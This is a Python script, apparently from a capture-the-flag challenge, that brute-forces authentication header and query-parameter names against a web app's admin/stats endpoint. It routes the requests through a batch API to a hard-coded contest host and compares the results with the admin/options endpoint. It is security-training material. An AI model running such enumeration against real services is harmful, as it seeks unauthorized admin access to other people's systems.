# -*- coding: utf-8 -*-
"""t101: admin/stats 为什么不吃 X-LP-Token？找它认哪个头/参数（只为把 WP 写全，flag 已到手）"""
import json
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()
STA = "/lp-json/lp/v2/admin/stats"
ADM = "/lp-json/lp/v2/admin/options"
USER = "adm_7f59bf"

def batch(path, headers=None, query=None):
    sub = {"path": path}
    if headers: sub["headers"] = headers
    if query: sub["params"] = query
    r = S.post(BASE + "/lp-json/lp/v2/batch", json={"requests": [sub]}, headers=UA, timeout=20)
    return r.json()["responses"][0]

print("=== A. stats 上的头名穷举（值=user_login）===")
names = ["X-LP-Token", "X-LP-Secret", "X-LP-Key", "X-LP-Sign", "X-LP-Signature",
         "X-LP-Stats", "X-LP-Admin", "X-LP-Auth", "X-LP-Session", "X-LP-Credential",
         "X-LP-User", "X-LP-User-Login", "X-Token", "X-Secret", "X-Auth-Token",
         "X-Admin-Token", "Token", "Secret", "Authorization", "X-Api-Key"]
hits = 0
for n in names:
    for v in (USER, USER.upper(), "1", "adm_7f59bf:" + USER):
        try:
            r = batch(STA, {n: v})
        except Exception as e:
            continue
        if r["status"] != 403:
            print("  *** %-20s = %-30r -> %s %s" % (n, v, r["status"], json.dumps(r["body"], ensure_ascii=False)[:200]))
            hits += 1
print("  hits:", hits)

print("\n=== B. stats 的查询参数（配 X-LP-Token）===")
keys = ["secret", "token", "key", "auth", "sign", "sig", "password", "pass",
        "user_login", "user", "admin", "lp_token", "lp_secret", "api_key"]
vals = [USER, USER.upper(), "1", "true", "litepress", "LitePress", "ISCTF"]
h2 = 0
for k in keys:
    for v in vals:
        try:
            r = batch(STA, {"X-LP-Token": USER}, {k: v})
        except Exception:
            continue
        if r["status"] != 403:
            print("  *** ?%s=%r -> %s %s" % (k, v, r["status"], json.dumps(r["body"], ensure_ascii=False)[:200]))
            h2 += 1
print("  hits:", h2)

print("\n=== C. 对照：options 用同一个头（确认 stats 是另一套判定）===")
for n in ["X-LP-Token", "X-LP-Secret"]:
    r = batch(ADM, {n: USER})
    print("  options %-14s -> %s %s" % (n, r["status"], json.dumps(r["body"], ensure_ascii=False)[:120]))
    r = batch(STA, {n: USER})
    print("  stats   %-14s -> %s" % (n, r["status"]))
